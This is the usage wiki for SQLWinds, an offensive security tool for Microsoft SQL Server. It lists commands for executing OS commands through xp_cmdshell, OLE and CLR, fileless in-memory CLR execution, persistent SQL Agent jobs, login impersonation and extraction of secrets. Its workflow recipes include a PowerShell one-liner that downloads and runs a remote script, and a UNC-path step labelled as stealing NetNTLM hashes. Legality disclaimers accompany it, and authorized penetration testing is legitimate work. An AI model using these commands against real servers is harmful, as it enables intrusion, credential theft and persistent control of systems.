# SQLWinds Wiki

Welcome to the official documentation for **SQLWinds**, a comprehensive offensive security tool for Microsoft SQL Server. This guide provides everything you need to effectively utilize its capabilities for authorized security testing and research.

## Getting Started

### What is SQLWinds?

SQLWinds is a command-line tool built in C# for security professionals. Think of it as an all-in-one platform that goes far beyond simple SQL queries. It's designed to help you:
*   **Assess** the security posture of a SQL Server.
*   **Exploit** misconfigurations to gain a foothold.
*   **Navigate** through a network from the database layer.
*   **Interact** with complex systems like Microsoft SCCM, all from a single, interactive console.

### Before You Begin

**A Critical Note on Legality and Ethics:**

SQLWinds is a powerful tool, and with great power comes great responsibility.
*   🚨 **You must only use this tool on systems you own or have explicit, written permission to test.**
*   🚨 **Unauthorized access to computer systems is a serious crime.**
*   🚨 **The developer (Chokri Hammedi, aka blue0x1) assumes no liability for the misuse of this software.**

By using SQLWinds, you agree to use it ethically and legally.

### Installation

1.  **Visit the [Releases page](https://github.com/blue0x1/sqlwinds/releases)**
2.  Download the latest `SQLWinds.zip` file.
3.  Extract it to a folder of your choice.
4.  That's it! No installation is needed. Just run `SQLWinds.exe` from your command line or PowerShell.

## Your First Connection

The most common way to use SQLWinds is by connecting directly from the command line. You need to specify your target and credentials.

**Basic Syntax:**
```bash
SQLWinds.exe --server <SERVER> [--user <USER> --pass <PASS> | --integrated] [options]
```

**Connection Examples:**

*   **Connect with SQL Authentication:**
    ```bash
    SQLWinds.exe --server sql01.corp.local --user sa --pass 'YourPassword123!'
    ```

*   **Connect with your current Windows user (Integrated Authentication):**
    ```bash
    SQLWinds.exe --server 10.0.0.5\SQLEXPRESS --integrated
    ```

*   **Connect and run a single command (then exit):**
    ```bash
    SQLWinds.exe --server dc01.corp.com --integrated --run-cmd "SELECT name FROM sys.databases"
    ```

If the connection is successful, you'll be dropped into the SQLWinds interactive prompt, ready for action.

```
sqlwinds>
```

## Complete Command Reference

### Command-Line Arguments

These arguments are used when first launching the tool.

| Argument | Description | Example |
| :--- | :--- | :--- |
| **`--server`** | **Required.** Target server (IP, hostname, or instance). | `--server 192.168.1.100` |
| `--user` | Username for SQL Server authentication. | `--user sa` |
| `--pass` | Password for the specified user. | `--pass P@ssw0rd!` |
| `--domain` | Domain for Windows authentication. | `--domain CORP` |
| `--db` | Initial database to connect to (default is `master`). | `--db msdb` |
| `--integrated` | Use Windows Integrated Authentication (current user). | `--integrated` |
| `--kerberos` | Use Kerberos authentication flow. | `--kerberos --user svc_sql --pass pass` |
| `--spn-check` | Query AD for SPNs for the target host. | `--spn-check` |
| `--spn-only` | Perform SPN check and exit. | `--spn-only` |
| `--encrypt` | Require TLS/SSL encryption. | `--encrypt` |
| `--trust-server-cert` | Trust server certificate (bypass CA validation). | `--trust-server-cert` |
| `--timeout` | Connection timeout in seconds (default: 15). | `--timeout 30` |
| `--run-cmd` | Execute a single SQL command and exit. | `--run-cmd "SELECT @@version"` |
| `--run-file` | Execute a SQL script from a file and exit. | `--run-file C:\query.sql` |
| `--info` | Gather and display extensive server info, then exit. | `--info` |
| `--getinstance` | Discover SQL instances on the domain, then exit. | `--getinstance` |
| `--enable-ole` | Enable OLE Automation Procedures, then exit. | `--enable-ole` |
| `--ole-cmd` | Execute OS command using OLE Automation, then exit. | `--ole-cmd "whoami"` |
| `--enable-xp-cmdshell` | Enable `xp_cmdshell`, then exit. | `--enable-xp-cmdshell` |
| `--disable-xp-cmdshell` | Disable `xp_cmdshell`, then exit. | `--disable-xp-cmdshell` |
| `--enable-clr` | Enable CLR integration, then exit. | `--enable-clr` |
| `--disable-clr` | Disable CLR integration, then exit. | `--disable-clr` |
| `--deploy-clr` | Deploy a CLR assembly from a file, then exit. | `--deploy-clr C:\myassembly.dll` |
| `--list-dbs` | List all databases with details, then exit. | `--list-dbs` |
| `--list-users` | List all SQL logins and database users, then exit. | `--list-users` |
| `--list-perms` | Show current user permissions, then exit. | `--list-perms` |
| `--security-audit` | Perform security configuration audit, then exit. | `--security-audit` |
| `--search-secrets` | Search for sensitive data, then exit. | `--search-secrets password` |
| `--list-secrets` | Extract potential secrets, then exit. | `--list-secrets` |
| `--list-services` | Show SQL Server service accounts, then exit. | `--list-services` |
| `--list-linkservers` | List linked servers, then exit. | `--list-linkservers` |
| `-h`, `--help` | Show help message and exit. | `--help` |

### Interactive REPL Commands

Type `help` at any time to see all available commands.

#### Core Enumeration & Information
| Command | Description | Example |
| :--- | :--- | :--- |
| `:info` | Shows detailed server information. | `:info` |
| `:dbs` | Lists all databases with details. | `:dbs` |
| `:tables [db] [schema]` | Lists tables in specified database/schema. | `:tables master dbo` |
| `:columns <table> [schema] [db]` | Lists columns for a table. | `:columns users dbo MyDB` |
| `:users` | Lists all SQL logins and database users. | `:users` |
| `:perms` | Shows current user permissions. | `:perms` |
| `:audit` | Performs security configuration audit. | `:audit` |
| `:search [term]` | Searches for sensitive data. | `:search password` |
| `:secrets` | Extracts potential secrets. | `:secrets` |
| `:services` | Shows SQL Server service accounts. | `:services` |
| `:list_linkservers` | Lists linked servers. | `:list_linkservers` |
| `:spn` | Checks AD for SPNs for target host. | `:spn` |

#### Execution & Exploitation
| Command | Description | Example |
| :--- | :--- | :--- |
| `:enable_xp_cmdshell` | Enables `xp_cmdshell`. | `:enable_xp_cmdshell` |
| `:disable_xp_cmdshell` | Disables `xp_cmdshell`. | `:disable_xp_cmdshell` |
| `:xp <command>` | Executes OS command via `xp_cmdshell`. | `:xp whoami` |
| `:enable_ole` | Enables OLE Automation. | `:enable_ole` |
| `:disable_ole` | Disables OLE Automation. | `:disable_ole` |
| `:ole_cmd <command>` | Executes OS command using OLE. | `:ole_cmd "calc.exe"` |
| `:enable_clr` | Enables CLR integration. | `:enable_clr` |
| `:disable_clr` | Disables CLR integration. | `:disable_clr` |
| `:deploy-clr <path>` | Deploys CLR assembly from file. | `:deploy-clr C:\cmd.dll` |
| `:list-assemblies` | Lists deployed CLR assemblies. | `:list-assemblies` |
| `:clr_exec <a> <c> <m> [p]` | Executes method from CLR assembly. | `:clr_exec MyAsm MyClass Run "arg"` |
| `:memclr "<path>" "<c>" "<m>" [p]` | **Fileless.** Executes CLR from memory. | `:memclr "C:\exec.dll" "NS.Class" "Method" "arg"` |
| `:remove-assembly <name>` | Removes CLR assembly. | `:remove-assembly MyAsm` |
| `:linkrpc <server> <cmd>` | Executes command through linked server. | `:linkrpc LINKEDSRV "whoami"` |
| `:agent_job create <name> <cmd>` | Creates persistent SQL Agent Job. | `:agent_job create MyJob "whoami"` |
| `:agent_job list` | Lists SQL Agent jobs. | `:agent_job list` |
| `:agent_job delete <name>` | Deletes SQL Agent job. | `:agent_job delete MyJob` |
| `:agent_job run <name>` | Runs SQL Agent job. | `:agent_job run MyJob` |
| `:impersonate <login>` | Impersonates a SQL login. | `:impersonate sa` |
| `:revert` | Reverts security context. | `:revert` |

#### Lateral Movement & Credential Access
| Command | Description | Example |
| :--- | :--- | :--- |
| `:unc_smb <path>` | Forces SMB authentication to UNC path. | `:unc_smb \\192.168.1.100\share` |
| `:regread <hive> <key> <value>` | Reads registry value. | `:regread HKEY_LOCAL_MACHINE Software\Microsoft value` |
| `:regread_all <hive> <key>` | Lists all values in registry key. | `:regread_all HKEY_LOCAL_MACHINE Software\Microsoft` |
| `:ls [path]` | Lists directory contents. | `:ls C:\Windows\Temp` |

#### Data Handling
| Command | Description | Example |
| :--- | :--- | :--- |
| `:upload <localPath> <table>` | Uploads file to table. | `:upload C:\file.txt MyTable` |
| `:download "<sql>" <localFile>` | Downloads binary from query. | `:download "SELECT content FROM files" out.pdf` |
| `:exportcsv "<query>" <path>` | Exports to CSV. | `:exportcsv "SELECT * FROM users" out.csv` |
| `:exportjson "<query>" <path>` | Exports to JSON. | `:exportjson "SELECT * FROM users" out.json` |
| `:plain` | Enters mode for pasting large scripts. | `:plain` |

#### SCCM Commands
| Command | Description | Example |
| :--- | :--- | :--- |
| `:sccm_info` | Detects SCCM database. | `:sccm_info` |
| `:sccm_inventory` | Shows inventory. | `:sccm_inventory` |
| `:sccm_collections [filter]` | Lists collections. | `:sccm_collections "All Systems"` |
| `:sccm_deployments` | Shows deployments. | `:sccm_deployments` |
| `:sccm_clients [filter]` | Lists clients. | `:sccm_clients inactive` |
| `:sccm_audit` | Performs SCCM audit. | `:sccm_audit` |
| `:sccm_application <name>` | Shows app details. | `:sccm_application "Chrome"` |

## Common Workflows & Recipes

### 1. The Basic Assessment
```bash
SQLWinds.exe --server target --integrated
sqlwinds> :info
sqlwinds> :perms
sqlwinds> :list_linkservers
sqlwinds> :audit
```

### 2. Getting an OS Shell
```bash
sqlwinds> :enable_xp_cmdshell
sqlwinds> :xp whoami /groups
sqlwinds> :xp powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://my-server/script.ps1')"
```

### 3. Stealing NetNTLM Hashes
```bash
sqlwinds> :unc_smb \\your-ip\fake_share
```

### 4. Using Plain Mode for Large Scripts
```
sqlwinds> :plain
SQL> -- Paste your large script here
SQL> BEGIN TRY
.....>     SELECT * FROM [ImportantTable];
.....>     EXEC sp_configure 'show advanced options', 1;
.....>     RECONFIGURE;
.....> END TRY
.....> BEGIN CATCH
.....>     SELECT ERROR_MESSAGE();
.....> END CATCH
.....> :execute
```

## FAQ

**Q: I get a login failed error. What's wrong?**
**A:** Double-check credentials and server format. Use `SERVER\INSTANCE` for named instances.

**Q: A command says I don't have permission.**
**A:** Many commands require `sysadmin`. Use `:perms` to check access level.

**Q: Is this tool detected by antivirus?**
**A:** Possibly. The techniques are monitored by EDR systems. Use only in authorized environments.

**Q: Can I contribute?**
**A:** Absolutely! Fork the repo and submit a Pull Request.

## Getting Help

If you need assistance:
1.  Check this Wiki and the main README
2.  Search [GitHub Issues](https://github.com/blue0x1/sqlwinds/issues)
3.  Open a new issue if needed

Happy (authorized) testing!

- Chokri (blue0x1)